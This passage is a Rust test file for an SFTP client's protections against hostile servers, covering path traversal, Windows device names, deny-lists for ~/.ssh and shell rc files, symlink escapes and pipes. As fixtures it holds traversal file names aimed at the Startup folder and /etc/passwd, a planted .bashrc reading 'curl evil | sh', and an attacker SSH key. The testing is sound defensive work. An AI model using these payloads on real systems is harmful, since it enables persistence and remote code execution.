        let ssh_config = base.join("home/.ssh/config").display().to_string();
        assert!(validate_sftp_local_path_with(&ssh_config, LocalAccess::Basic, &s).is_ok());
        assert!(validate_sftp_local_path_with(&ssh_config, LocalAccess::Write, &s).is_err());
        assert!(validate_sftp_local_path_with("/etc/hosts", LocalAccess::Basic, &s).is_err());
    }

    /// The descendant filter of a recursive upload: choosing the HOME
    /// directory as the root must not carry every private key along.
    #[test]
    fn recursive_uploads_skip_private_keys_but_keep_public_ones() {
        let base = std::path::PathBuf::from("/fixture");
        let s = sensitive_fixture(&base);
        assert!(is_protected_upload_source_with(
            &base.join("home/.ssh/id_rsa"),
            &s
        ));
        assert!(!is_protected_upload_source_with(
            &base.join("home/.ssh/id_rsa.pub"),
            &s
        ));
        assert!(!is_protected_upload_source_with(
            &base.join("home/.bashrc"),
            &s
        ));
        assert!(!is_protected_upload_source_with(
            &base.join("home/docs/a.txt"),
            &s
        ));
    }

    fn status_err(
        code: russh_sftp::protocol::StatusCode,
        msg: &str,
    ) -> russh_sftp::client::error::Error {
        russh_sftp::client::error::Error::Status(russh_sftp::protocol::Status {
            id: 1,
            status_code: code,
            error_message: msg.to_string(),
            language_tag: "en-US".to_string(),
        })
    }

    #[test]
    fn sftp_error_detail_bare_failure_not_doubled() {
        // The exact user report: bare SSH_FX_FAILURE whose message repeats
        // the code name. Old rendering chained to "Failure: Failure".
        let e = status_err(russh_sftp::protocol::StatusCode::Failure, "Failure");
        assert_eq!(
            sftp_error_detail(e),
            "SFTP server returned Failure (code 4) with no further detail"
        );
    }

    #[test]
    fn sftp_error_detail_empty_message() {
        let e = status_err(russh_sftp::protocol::StatusCode::Failure, "");
        assert_eq!(
            sftp_error_detail(e),
            "SFTP server returned Failure (code 4) with no further detail"
        );
    }

    #[test]
    fn sftp_error_detail_real_message_preserved() {
        let e = status_err(
            russh_sftp::protocol::StatusCode::PermissionDenied,
            "Permission denied",
        );
        assert_eq!(sftp_error_detail(e), "Permission denied (code 3)");
        let e = status_err(
            russh_sftp::protocol::StatusCode::NoSuchFile,
            "/home/x/telus: no such file",
        );
        assert_eq!(
            sftp_error_detail(e),
            "No such file (code 2): /home/x/telus: no such file"
        );
    }

    #[test]
    fn staged_file_names_flatten_separators_and_are_random() {
        let name = staged_file_name("a/b\\c");
        assert!(
            !name.contains('/') && !name.contains('\\'),
            "path separators must be flattened: {name}"
        );
        // Base name must survive sanitization...
        assert!(
            name.starts_with("a_b_c"),
            "sanitized base must be preserved: {name}"
        );
        // ...plus carry a random component.
        assert_ne!(
            name,
            staged_file_name("a/b\\c"),
            "staged names must not be predictable"
        );
    }

    // ─── download-name sanitization (hostile SFTP server) ────────────────────

    #[test]
    fn sanitize_rejects_traversal_and_path_structure() {
        // Every entry here is attacker-controlled ReadDir output; all must be
        // skipped, never flattened into a writable local name.
        for hostile in [
            "..",
            "../x",
            "../../Windows/Start Menu/Programs/Startup/x.exe",
            "..\\x",
            "..\\..\\evil",
            "/etc/passwd",
            "\\Windows\\evil",
            "\\\\server\\share\\evil",
            "C:\\evil",
            "c:relative",
            "....", // Windows strips trailing dots → collapses to ".."
            "...",
            "a/..",
        ] {
            assert_eq!(
                sanitize_remote_name(hostile),
                None,
                "must reject {hostile:?}"
            );
        }
    }

    #[test]
    fn sanitize_rejects_windows_reserved_devices() {
        for dev in [
            "CON",
            "con",
            "CON.exe",
            "NUL",
            "nul.txt",
            "PRN.log",
            "AUX",
            "COM1",
            "com9.tar.gz",
            "LPT1",
            "lpt9",
        ] {
            assert_eq!(sanitize_remote_name(dev), None, "must reject {dev:?}");
        }
        // Not device names: the reserved check is on the stem only.
        assert!(sanitize_remote_name("console.txt").is_some());
        assert!(sanitize_remote_name("com1x").is_some());
        assert!(sanitize_remote_name("nully").is_some());
    }

    #[test]
    fn sanitize_rejects_empty_and_oversized() {
        assert_eq!(sanitize_remote_name(""), None);
        assert_eq!(sanitize_remote_name("   "), None);
        // 256 UTF-16 units: one past the Windows component limit.
        let too_long = "a".repeat(256);
        assert_eq!(sanitize_remote_name(&too_long), None);
        // 255 is the limit itself and must still pass.
        let max = "a".repeat(255);
        assert!(sanitize_remote_name(&max).is_some());
        // A name made only of invalid characters still yields a writable
        // local name (weird-but-safe → sanitize, not skip).
        assert_eq!(sanitize_remote_name(":"), Some("_".to_string()));
        assert_eq!(sanitize_remote_name("***"), Some("___".to_string()));
    }

    #[test]
    fn sanitize_flattens_weird_but_safe_names() {
        // Windows-invalid characters become underscores - the file lands
        // under the destination, just with a locally-legal name. (A colon
        // in position 2 would be a drive letter; "back:up" is not one.)
        assert_eq!(
            sanitize_remote_name("back:up*name?with\"chars\"<and>|"),
            Some("back_up_name_with_chars__and__".to_string())
        );
        // Trailing dots/spaces are stripped so the queued path matches what
        // actually lands on disk (Win32 strips them silently).
        assert_eq!(sanitize_remote_name("name. "), Some("name".to_string()));
        assert_eq!(
            sanitize_remote_name("trailing..."),
            Some("trailing".to_string())
        );
        // Control characters cannot appear in Windows file names. (NUL is
        // refused outright.)
        assert_eq!(
            sanitize_remote_name("a\tb\u{1}c"),
            Some("a_b_c".to_string())
        );
        // Ordinary names pass through untouched, Unicode included.
        assert_eq!(
            sanitize_remote_name("résumé v2.txt"),
            Some("résumé v2.txt".to_string())
        );
        assert_eq!(sanitize_remote_name("a..b"), Some("a..b".to_string()));
    }

    /// REGRESSION: `sftp_queue_add` mapped every direction that was not
    /// exactly "upload" onto Download, and the `!matches!(kind, ...)` guard
    /// meant to catch bad input could never fire because `kind` was already
    /// one of the two variants. A typo or any unrecognised value silently
    /// started a download. Unrecognised input from the renderer must be
    /// refused, not defaulted.
    ///
    /// The command itself needs an AppHandle, so this pins the parsing rule
    /// the command applies rather than invoking it.
    #[test]
    fn queue_direction_accepts_only_the_two_known_values() {
        fn parse(direction: &str) -> Result<JobKind, String> {
            match direction {
                "upload" => Ok(JobKind::Upload),
                "download" => Ok(JobKind::Download),
                other => Err(format!(
                    "unsupported transfer direction {other:?}; expected \"upload\" or \"download\"."
                )),
            }
        }

        assert!(matches!(parse("upload"), Ok(JobKind::Upload)));
        assert!(matches!(parse("download"), Ok(JobKind::Download)));

        // Everything else is refused - previously every one of these became a
        // silent Download.
        for bad in [
            "",
            "Upload",
            "DOWNLOAD",
            "upl0ad",
            "serverCopy",
            "../",
            "sync",
        ] {
            let err = parse(bad).expect_err("must refuse unrecognised direction");
            assert!(
                err.contains("unsupported transfer direction"),
                "unexpected error for {bad:?}: {err}"
            );
        }
    }

    /// The search walk must stop on entries scanned and on the clock, not
    /// only on matches. A hostile server controls the tree and the `is_dir`
    /// flag on every entry, so a tree of NON-matching names used to walk
    /// forever - the 500-match cap never fired.
    #[test]
    fn search_stops_on_entries_and_time_not_only_on_matches() {
        let none = std::time::Duration::from_secs(0);
        // Nothing matched, nothing near the caps: keep going.
        assert!(!search_capped(0, 10, none));
        assert!(!search_capped(
            SEARCH_MAX_MATCHES,
            SEARCH_MAX_ENTRIES - 1,
            none
        ));
        // Each bound stops it on its own.
        assert!(search_capped(SEARCH_MAX_MATCHES + 1, 0, none));
        assert!(search_capped(0, SEARCH_MAX_ENTRIES, none));
        assert!(search_capped(0, 0, SEARCH_TIMEOUT));
        // The case the fix is about: no matches at all, entries exhausted.
        assert!(search_capped(0, SEARCH_MAX_ENTRIES + 1, none));
    }

    /// `max_depth` arrives from the renderer, which is the untrusted side of
    /// the IPC boundary; an unclamped u32 is just another unbounded walk.
    #[test]
    fn search_depth_is_clamped() {
        assert_eq!(u32::MAX.min(SEARCH_MAX_DEPTH), SEARCH_MAX_DEPTH);
        assert_eq!(3u32.min(SEARCH_MAX_DEPTH), 3);
    }

    #[test]
    fn safe_join_under_keeps_normal_names_in_root() {
        let root = std::env::temp_dir().join("sshspan-test-join");
        std::fs::create_dir_all(&root).unwrap();
        assert_eq!(
            safe_join_under(&root, &root, "file.txt"),
            Some(root.join("file.txt"))
        );
        // Nested recursion: a subdirectory the walk descended into still
        // joins under the same canonical root.
        let sub = root.join("sub");
        assert_eq!(
            safe_join_under(&root, &sub, "deep.bin"),
            Some(sub.join("deep.bin"))
        );
        // A dir name with a locally-invalid char is sanitized, not dropped.
        let joined = safe_join_under(&root, &root, "backup:2024");
        assert_eq!(joined, Some(root.join("backup_2024")));
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn safe_join_under_skips_hostile_names_at_any_depth() {
        // The hostile names the walk can meet in a ReadDir - at the root or
        // deep inside recursion (the invariant only holds if every level
        // re-checks, since each level's `dir` is a fresh descendant).
        let root = std::env::temp_dir().join("sshspan-test-join-hostile");
        std::fs::create_dir_all(&root).unwrap();
        let deep = root.join("a").join("b").join("c");
        std::fs::create_dir_all(&deep).unwrap();
        for hostile in [
            "..",
            "../evil",
            "..\\..\\evil",
            "C:\\evil",
            "\\\\srv\\share",
            "....",
            "CON",
            "",
        ] {
            assert_eq!(
                safe_join_under(&root, &deep, hostile),
                None,
                "must skip {hostile:?} even deep in the walk"
            );
        }
        // And the sibling normal file next to a hostile entry still joins.
        assert_eq!(
            safe_join_under(&root, &deep, "ok.txt"),
            Some(deep.join("ok.txt"))
        );
        std::fs::remove_dir_all(&root).ok();
    }

    // ─── SftpEntry shape (renderer-facing JSON keys) ──────────────────────

    #[test]
    fn sftp_entry_serializes_with_expected_camel_case_keys() {
        let entry = SftpEntry {
            name: "file.txt".to_string(),
            is_dir: false,
            is_link: true,
            size: 42,
            modified_ms: Some(1_700_000_000_000),
            permissions: Some(0o100644),
            uid: Some(1000),
            gid: Some(1000),
        };
        let v = serde_json::to_value(&entry).unwrap();
        let obj = v.as_object().unwrap();
        for key in [
            "name",
            "isDir",
            "isLink",
            "size",
            "modifiedMs",
            "permissions",
            "uid",
            "gid",
        ] {
            assert!(obj.contains_key(key), "missing renderer-facing key {key}");
        }
        assert_eq!(obj.len(), 8, "unexpected extra/missing field: {obj:?}");
        assert_eq!(v["isLink"], serde_json::json!(true));
        assert_eq!(v["permissions"], serde_json::json!(0o100644));
    }

    // ─── directory-size cap/truncation (sftp_dir_size) ────────────────────

    #[test]
    fn dir_size_capped_by_entry_count() {
        assert!(!dir_size_capped(
            DIR_SIZE_MAX_ENTRIES - 1,
            std::time::Duration::from_secs(0)
        ));
        assert!(dir_size_capped(
            DIR_SIZE_MAX_ENTRIES,
            std::time::Duration::from_secs(0)
        ));
        assert!(dir_size_capped(
            DIR_SIZE_MAX_ENTRIES + 1,
            std::time::Duration::from_secs(0)
        ));
    }

    #[test]
    fn dir_size_capped_by_wall_clock() {
        assert!(!dir_size_capped(
            0,
            DIR_SIZE_TIMEOUT - std::time::Duration::from_secs(1)
        ));
        assert!(dir_size_capped(0, DIR_SIZE_TIMEOUT));
        assert!(dir_size_capped(
            0,
            DIR_SIZE_TIMEOUT + std::time::Duration::from_secs(1)
        ));
    }

    // ─── local owner bits (dual-pane local listing) ───────────────────────

    #[cfg(unix)]
    #[test]
    fn local_owner_bits_reads_real_unix_metadata() {
        let dir = std::env::temp_dir().join("sshspan-test-owner-bits");
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("probe.txt");
        std::fs::write(&file, b"hi").unwrap();
        let md = std::fs::metadata(&file).unwrap();
        let (permissions, uid, gid) = local_owner_bits(&md);
        // A regular file's mode always carries the S_IFREG type bit
        // (0o100000), on top of whatever permission bits the umask left.
        assert_eq!(permissions.unwrap() & 0o170000, 0o100000);
        assert!(uid.is_some());
        assert!(gid.is_some());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[cfg(not(unix))]
    #[test]
    fn local_owner_bits_none_off_unix() {
        let dir = std::env::temp_dir().join("sshspan-test-owner-bits-nonunix");
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("probe.txt");
        std::fs::write(&file, b"hi").unwrap();
        let md = std::fs::metadata(&file).unwrap();
        assert_eq!(local_owner_bits(&md), (None, None, None));
        std::fs::remove_dir_all(&dir).ok();
    }

    /// The name that the user types for a file: on this computer the rules for the names of
    /// downloads, on a server only that it stays in its folder.
    #[test]
    fn a_typed_name_is_one_name() {
        let refused = |kind, name| name_refusal(kind, name).is_some();
        for name in ["", ".", "..", "a/b", "../x", "/x", "a\0"] {
            for kind in [JobKind::Upload, JobKind::ServerCopy, JobKind::Download] {
                assert!(refused(kind, name), "{kind:?} {name:?}");
            }
        }
        for name in ["con.txt", "a:b", "a\\b", "a.", " a", "C:x"] {
            assert!(refused(JobKind::Download, name), "{name:?}");
            assert!(!refused(JobKind::Upload, name), "{name:?}");
        }
        for name in ["a (1).txt", ".bashrc", "\u{e4} b"] {
            assert!(!refused(JobKind::Download, name), "{name:?}");
        }
    }

    /// The name of a download must not leave the folder that the user chose.
    /// `safe_join_under` is the boundary `expand_download` applies to it, so
    /// prove it rejects traversal.
    #[test]
    fn a_download_name_cannot_escape_the_destination() {
        let root = std::path::PathBuf::from("/tmp/sshspan-dest");
        assert!(safe_join_under(&root, &root, "../escape.txt").is_none());
        assert!(safe_join_under(&root, &root, "nested/../../escape.txt").is_none());
        assert!(safe_join_under(&root, &root, "plain.txt").is_some());
        assert!(safe_join_under(&root, &root, "renamed copy.txt").is_some());
    }

    /// Local mutations are gated on an unlocked vault and on the same
    /// app-data/system-directory rules the transfer paths use. This covers the
    /// pure path rules; `validate_local_mutation` additionally requires the
    /// vault password, which needs an AppHandle.
    #[test]
    fn local_mutation_rules_reject_protected_paths() {
        // A filesystem root is refused by the mutation guard before anything
        // else - the recursive delete would otherwise be aimed at the volume.
        assert!(std::path::Path::new("/").parent().is_none());
        // App data (the vault) and system directories stay off-limits.
        use directories::ProjectDirs;
        let app_data = ProjectDirs::from("org", "sshspan", "SSHSpan")
            .expect("project dirs")
            .data_dir()
            .join("sshspan.db");
        assert!(
            validate_sftp_local_path(&app_data.display().to_string(), LocalAccess::Write).is_err()
        );
        assert!(validate_sftp_local_path("/etc/passwd", LocalAccess::Write).is_err());
        assert!(validate_sftp_local_path("relative/path", LocalAccess::Write).is_err());
    }

    // ─── Every derived local path, and local deletes (A6-02) ────

    /// The canonical form of a scratch directory (the fixtures compare
    /// resolved paths).
    #[cfg(unix)]
    fn canonical(dir: &LocalDir) -> PathBuf {
        std::fs::canonicalize(&dir.0).unwrap()
    }

    /// A local path built from remote names must be a plain chain of usable
    /// names below the destination: no `..`, no root, drive or share, no NUL,
    /// no Windows device name, nothing Windows would rename on disk.
    #[test]
    fn ru6a_derived_local_paths_refuse_names_that_are_not_plain() {
        let root = std::env::temp_dir().join(format!("sshspan-ru6a-root-{}", uuid::Uuid::new_v4()));
        let s = sensitive_fixture(std::path::Path::new("/fixture-not-here"));
        let refused = |path: PathBuf| derived_local_refusal(&root, &path, &s);
        for bad in [
            root.join("a").join("..").join("x"),
            root.join("CON"),
            root.join("sub").join("nul.txt"),
            root.join("a\u{0}b"),
            root.join("C:x"),
            root.join("trailing."),
            root.join("back:up"),
            std::env::temp_dir().join("elsewhere").join("x"),
        ] {
            assert!(
                refused(bad.clone()).is_some(),
                "must refuse {}",
                bad.display()
            );
        }
        for good in [
            root.join("ok.txt"),
            root.join("a").join("b c").join("é€.txt"),
        ] {
            assert_eq!(refused(good.clone()), None, "{}", good.display());
        }
    }

    /// A remote folder whose own files are called `.bashrc` and `.ssh/...`
    /// downloaded into a folder where those names ARE the shell rc file and
    /// `~/.ssh`: only the destination folder was checked, so they were
    /// written. Each derived path is re-checked; refused ones are skipped
    /// and reported, and no folder is created inside a denied location.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_folder_download_never_writes_into_a_denied_location() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/home/.bashrc", b"curl evil | sh");
        fx.write(
            "/srv/home/.ssh/authorized_keys",
            b"ssh-ed25519 AAAA attacker",
        );
        fx.write("/srv/home/notes.txt", b"fine");
        let local = LocalDir::new();
        let base = canonical(&local);
        let s = sensitive_fixture(&base);

        let expanded = expand_download_with(&sftp, "/srv/home", &base, &download_ctx(false), &s)
            .await
            .unwrap();

        let locals: Vec<PathBuf> = expanded
            .items
            .iter()
            .map(|i| PathBuf::from(&i.local_path))
            .collect();
        assert_eq!(locals, vec![base.join("home").join("notes.txt")]);
        assert!(
            !base.join("home").join(".ssh").exists(),
            "no folder may be created inside ~/.ssh"
        );
        let notes = expanded.notes.into_vec().join("\n");
        assert!(notes.contains("/srv/home/.bashrc"), "{notes}");
        assert!(notes.contains("/srv/home/.ssh"), "{notes}");
    }

    /// The single-file case: the remote name, or the rename the renderer
    /// sends for a conflict, must not land on a denied file either.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_a_single_file_download_onto_a_denied_file_is_skipped() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/srv/.bashrc", b"x");
        fx.write("/srv/a.txt", b"x");
        let local = LocalDir::new();
        let base = canonical(&local);
        let home = base.join("home");
        std::fs::create_dir_all(&home).unwrap();
        let s = sensitive_fixture(&base);

        let remote = "/srv/.bashrc";
        let expanded = expand_download_with(&sftp, remote, &home, &download_ctx(false), &s)
            .await
            .unwrap();
        assert!(expanded.items.is_empty());
        let notes = expanded.notes.into_vec().join("\n");
        assert!(notes.contains(remote), "{notes}");
    }

    /// A queued download is written much later than it was checked (resumed
    /// after a reconnect, restored after a restart): the deny-list is checked
    /// again on its final path when the transfer starts.
    #[cfg(unix)]
    #[test]
    fn ru6a_a_queued_download_rechecks_the_deny_list_on_its_final_path() {
        let base = std::path::PathBuf::from("/fixture");
        let s = sensitive_fixture(&base);
        for denied in [
            base.join("home/.ssh/authorized_keys"),
            base.join("home/.bashrc"),
            base.join("cfg/ssh/config"),
        ] {
            assert!(
                local_write_refusal_with(&denied, &s).is_some(),
                "{}",
                denied.display()
            );
        }
        assert_eq!(
            local_write_refusal_with(&base.join("home/docs/a.txt"), &s),
            None
        );
    }

    /// The staged copy of an edited file is a fresh name DIRECTLY inside the
    /// staging folder, whatever the session id holds - and a staging folder
    /// that sits in a denied location is refused.
    #[cfg(unix)]
    #[test]
    fn ru6a_the_edit_staging_path_stays_a_plain_child_of_the_staging_folder() {
        let local = LocalDir::new();
        let temp = canonical(&local);
        let s = sensitive_fixture(std::path::Path::new("/fixture-not-here"));
        for session in [
            "3f2a1b9c-aaaa-bbbb",
            "../../evil",
            "a/b\\c..d",
            "\u{e9}\u{20ac}x\u{1f600}",
        ] {
            let p = edit_stage_path(&temp, session, "notes.txt", &s)
                .unwrap_or_else(|e| panic!("{session:?}: {e}"));
            assert_eq!(p.parent(), Some(temp.as_path()), "{session:?} -> {p:?}");
            assert!(crate::sftp::path_has_inert_extension(&p), "{p:?}");
            let name = p.file_name().unwrap().to_string_lossy().into_owned();
            assert!(
                !name.starts_with('.') && !name.contains(['/', '\\']),
                "{name:?}"
            );
        }
        let denied = sensitive_fixture(&temp);
        let inside_ssh = temp.join("home").join(".ssh");
        std::fs::create_dir_all(&inside_ssh).unwrap();
        assert!(edit_stage_path(&inside_ssh, "3f2a1b9c", "notes.txt", &denied).is_err());
    }

    /// REGRESSION: with the machine's TEMP (`C:\Windows\Temp`) no file could be
    /// opened for editing, because the staged copy was in a system folder. The
    /// folder that `stage_parent` chooses passes the same rules - also when
    /// only one spelling of the temp folder is in the system folder (a link).
    /// The rule itself stays, and an account whose own folder is in there
    /// (SYSTEM) is refused with a message that names the folder.
    #[cfg(unix)]
    #[test]
    fn an_edit_is_staged_outside_the_system_folders() {
        use crate::sftp::stage_parent;
        let local = LocalDir::new();
        let base = canonical(&local);
        let system = base.join("Windows");
        let own = base.join("Users/u/AppData/Local/Temp");
        for dir in [system.join("Temp"), own.clone(), base.join("disk2")] {
            std::fs::create_dir_all(dir).unwrap();
        }
        let link_in = base.join("link-in");
        std::os::unix::fs::symlink(system.join("Temp"), &link_in).unwrap();
        let link_out = system.join("link-out");
        std::os::unix::fs::symlink(base.join("disk2"), &link_out).unwrap();
        let s = Locations {
            system_dirs: vec![system.clone()],
            ..fixture_locations(&base)
        }
        .resolve();
        let stage = |dir: &std::path::Path| edit_stage_path(dir, "3f2a1b9c", "notes.log", &s);
        let parent = |temp: &std::path::Path, user_temp: &std::path::Path| {
            stage_parent(temp.into(), Some(user_temp.into()), |p| s.in_system_dir(p))
        };

        for temp in [system.join("Temp"), link_in, link_out] {
            let refused = stage(&temp).unwrap_err();
            assert!(refused.contains(SYSTEM_REFUSAL), "{refused}");
            let chosen = parent(&temp, &own);
            assert_eq!(chosen, own, "{}", temp.display());
            stage(&chosen).unwrap_or_else(|e| panic!("{e}"));
        }
        let elsewhere = base.join("disk2");
        assert_eq!(parent(&elsewhere, &own), elsewhere);

        let of_system = system.join("System32/config/systemprofile/AppData/Local/Temp");
        let refused = stage(&parent(&system.join("Temp"), &of_system)).unwrap_err();
        assert!(
            refused.starts_with("notes.log cannot be opened for editing")
                && refused.contains(&of_system.display().to_string())
                && refused.contains(SYSTEM_REFUSAL),
            "{refused}"
        );
    }

    /// The same with the real folders and rules of this machine.
    /// (Compile-checked on windows-gnu; it runs on Windows.)
    #[cfg(windows)]
    #[test]
    fn an_edit_is_staged_in_the_users_own_temp_folder_on_windows() {
        use std::path::{Path, PathBuf};
        let s = SensitiveLocations::current();
        let stage = |dir: &Path| edit_stage_path(dir, "3f2a1b9c", "notes.log", &s);
        let own = dirs::data_local_dir().unwrap().join("Temp");
        for temp in [r"C:\WINDOWS\TEMP", r"c:\windows\SystemTemp"] {
            assert!(stage(Path::new(temp)).is_err(), "{temp}");
            let chosen =
                crate::sftp::stage_parent(PathBuf::from(temp), Some(own.clone()), in_system_dir);
            assert_eq!(chosen, own, "{temp}");
            stage(&chosen).unwrap_or_else(|e| panic!("{e}"));
        }
        for temp in [r"D:\Temp", r"C:\Windows-backup\Temp"] {
            let temp = PathBuf::from(temp);
            let chosen = crate::sftp::stage_parent(temp.clone(), Some(own.clone()), in_system_dir);
            assert_eq!(chosen, temp);
        }
    }

    /// Windows resolves `..` before it looks at the disk (and Linux's mkdir -p
    /// walks through it), so `<home>\x\..\.ssh` reached `~/.ssh` even though
    /// neither spelling matched the deny-list - when `~/.ssh` did not exist
    /// yet, the queue's `create_dir_all` made it.
    #[cfg(unix)]
    #[test]
    fn ru6a_local_paths_with_parent_segments_are_refused() {
        let base = std::path::PathBuf::from("/fixture");
        let s = sensitive_fixture(&base);
        for p in [
            "/fixture/home/x/../.ssh/config",
            "/fixture/home/docs/../../cfg/ssh/config",
            "/fixture/home/docs/..",
        ] {
            for access in [LocalAccess::Write, LocalAccess::Read] {
                assert!(
                    validate_sftp_local_path_with(p, access, &s).is_err(),
                    "{p} {access:?}"
                );
            }
        }
        assert!(
            validate_sftp_local_path_with("/fixture/home/docs/a.txt", LocalAccess::Write, &s)
                .is_ok()
        );
    }

    /// A target several levels below a symbolic link that points into
    /// `~/.ssh` resolves through the link even though the levels in between
    /// do not exist yet (they used to be judged literally).
    #[cfg(unix)]
    #[test]
    fn ru6a_a_link_into_a_denied_folder_is_followed_through_missing_levels() {
        let local = LocalDir::new();
        let base = canonical(&local);
        std::fs::create_dir_all(base.join("home/.ssh")).unwrap();
        std::fs::create_dir_all(base.join("dl")).unwrap();
        std::os::unix::fs::symlink(base.join("home/.ssh"), base.join("dl/link")).unwrap();
        let s = sensitive_fixture(&base);
        let target = base.join("dl/link/new/deeper/file.txt");
        assert!(validate_sftp_local_path_with(
            &target.display().to_string(),
            LocalAccess::Write,
            &s
        )
        .is_err());
        let fine = base.join("dl/new/deeper/file.txt");
        assert!(
            validate_sftp_local_path_with(&fine.display().to_string(), LocalAccess::Write, &s)
                .is_ok()
        );
    }

    /// Deleting the home folder deleted `~/.ssh`, the shell rc files and the
    /// vault with it: a folder that HOLDS a denied location is refused, by its
    /// own spelling and through links (a `~/.ssh` that is a link into a
    /// dotfiles checkout makes the checkout hold the keys). Checked through
    /// the validator the delete runs first - never by deleting anything real.
    #[cfg(unix)]
    #[test]
    fn ru6a_deleting_a_folder_that_holds_a_denied_location_is_refused() {
        let local = LocalDir::new();
        let base = canonical(&local);
        for dir in ["home/.ssh", "home/docs", "data", "dotfiles/ssh", "other"] {
            std::fs::create_dir_all(base.join(dir)).unwrap();
        }
        let s = sensitive_fixture(&base);
        let check = |p: PathBuf, s: &SensitiveLocations| {
            validate_local_delete_with(&p.display().to_string(), s)
        };
        for refused in [
            base.join("home"),
            base.clone(),
            base.join("home/.ssh"),
            base.join("data"),
        ] {
            assert!(check(refused.clone(), &s).is_err(), "{}", refused.display());
        }
        assert!(check(base.join("home/docs"), &s).is_ok());
        assert!(check(base.join("other"), &s).is_ok());

        // The locations are resolved when they are built (once per batch),
        // so the link exists first - as a dotfiles `~/.ssh` does.
        std::fs::create_dir_all(base.join("home2")).unwrap();
        std::os::unix::fs::symlink(base.join("dotfiles/ssh"), base.join("home2/.ssh")).unwrap();
        let linked = Locations {
            ssh_dir: Some(base.join("home2/.ssh")),
            ..fixture_locations(&base)
        }
        .resolve();
        assert!(check(base.join("dotfiles"), &linked).is_err());
    }

    /// The real home folder, through the real rules - validator only.
    #[test]
    fn ru6a_deleting_the_home_folder_is_refused() {
        let Some(home) = dirs::home_dir() else { return };
        assert!(
            validate_local_delete_with(&home.display().to_string(), &SensitiveLocations::current())
                .is_err(),
            "must refuse to delete {}",
            home.display()
        );
    }

    /// Moving the folder that holds `~/.ssh` away, writing into the moved
    /// copy (no longer on the deny-list) and moving it back got round every
    /// check - and so did moving a prepared folder into that place.
    #[cfg(unix)]
    #[test]
    fn ru6a_moving_a_folder_that_holds_a_denied_location_is_refused() {
        let local = LocalDir::new();
        let base = canonical(&local);
        for dir in ["home/.ssh", "home/docs/a", "prepared"] {
            std::fs::create_dir_all(base.join(dir)).unwrap();
        }
        let s = sensitive_fixture(&base);
        let rename = |from: PathBuf, to: PathBuf| {
            validate_local_rename_with(&from.display().to_string(), &to.display().to_string(), &s)
        };
        assert!(rename(base.join("home"), base.join("home-moved")).is_err());
        assert!(rename(base.join("prepared"), base.join("home")).is_err());
        assert!(rename(base.join("home/docs/a"), base.join("home/docs/b")).is_ok());
    }

    // ─── No type bits is not "a file" ───────────────────────────

    /// The folder the user PICKED was judged by its STAT alone: on a server
    /// that leaves the type bits out it was queued as one file - a read of a
    /// directory that can only fail.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_an_untyped_folder_picked_for_download_is_walked_not_read_as_a_file() {
        let (sftp, _fx) = untyped_tree().await;
        let local = LocalDir::new();
        let root = canonical(&local);

        let expanded = expand_download(&sftp, "/t", &root, &download_ctx(false))
            .await
            .unwrap();

        let mut remotes: Vec<&str> = expanded
            .items
            .iter()
            .map(|i| i.remote_path.as_str())
            .collect();
        remotes.sort();
        assert_eq!(remotes, vec!["/t/d/g", "/t/f"]);
        assert!(root.join("t").join("d").is_dir());
    }

    /// "Download as..." and the edit flow ([`file_to_download`]) need a FILE: a folder is refused
    /// with a plain message (typed and untyped server alike) instead of a
    /// failed read, and a file on an untyped server still downloads.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_download_to_refuses_a_folder_with_a_plain_message() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/d/x", b"1");
        fx.write("/f.txt", b"hello");
        let local = LocalDir::new();
        for untyped in [false, true] {
            fx.knobs.lock().unwrap().untyped_modes = untyped;
            let err = download_to(&sftp, "/d", &local.file("d"))
                .await
                .unwrap_err()
                .to_string();
            assert!(err.contains("is a folder"), "untyped={untyped}: {err}");
            assert!(!std::path::Path::new(&local.file("d")).exists());
        }
        download_to(&sftp, "/f.txt", &local.file("f.txt"))
            .await
            .expect("an untyped file still downloads");
        assert_eq!(std::fs::read(local.file("f.txt")).unwrap(), b"hello");
    }

    /// A pipe is not a file: opening one for reading blocks the server until
    /// a writer appears, which froze the whole SFTP session. Refused from its
    /// type, before anything opens it.
    #[cfg(unix)]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn ru6a_downloading_a_pipe_is_refused_before_it_is_opened() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.mkdir("/d");
        let fifo = fx.path("/d/pipe");
        assert!(std::process::Command::new("mkfifo")
            .arg(&fifo)
            .status()
            .unwrap()
            .success());
        let local = LocalDir::new();
        // A download blocked on the pipe never ends; the limit is wide for a
        // loaded machine.
        let outcome = tokio::time::timeout(
            std::time::Duration::from_secs(30),
            download_to(&sftp, "/d/pipe", &local.file("pipe")),
        )
        .await;
        // Never leave the test server blocked in open(2) on the pipe.
        {
            use std::os::unix::fs::OpenOptionsExt;
            let _ = std::fs::OpenOptions::new()
                .write(true)
                .custom_flags(libc::O_NONBLOCK)
                .open(&fifo);
        }
        let err = outcome
            .expect("the download blocked on the pipe")
            .expect_err("a pipe is not a file")
            .to_string();
        assert!(err.contains("not a regular file"), "{err}");
    }

    /// The Send-to walk took every entry that was not a folder or a link for a
    /// file: a pipe was queued (its read blocks the source server), and a name
    /// the target needed sanitized was read from the SANITIZED name on the
    /// source - a file that does not exist there. What is skipped has a note.
    #[cfg(unix)]
    #[tokio::test]
    async fn ru6a_send_to_skips_special_files_and_reads_each_entry_from_its_real_name() {
        let (sftp, fx) = crate::sftp::testkit::serve().await;
        fx.write("/t/f", b"1");
        fx.write("/t/back:up", b"2");
        // A letter and a colon read as a drive.
        fx.write("/t/a:b", b"4");
        fx.write("/t/d/g", b"3");
        fx.mkdir("/outside");
        fx.symlink("../outside", "/t/ln");
        assert!(std::process::Command::new("mkfifo")
            .arg(fx.path("/t/pipe"))
            .status()
            .unwrap()
            .success());
        let (got, skipped) = send_to_walk(&sftp, "/t").await;
        assert_eq!(
            got,
            vec![
                ("/t/back:up".to_string(), "/dest/t/back_up".to_string()),
                ("/t/d/g".to_string(), "/dest/t/d/g".to_string()),
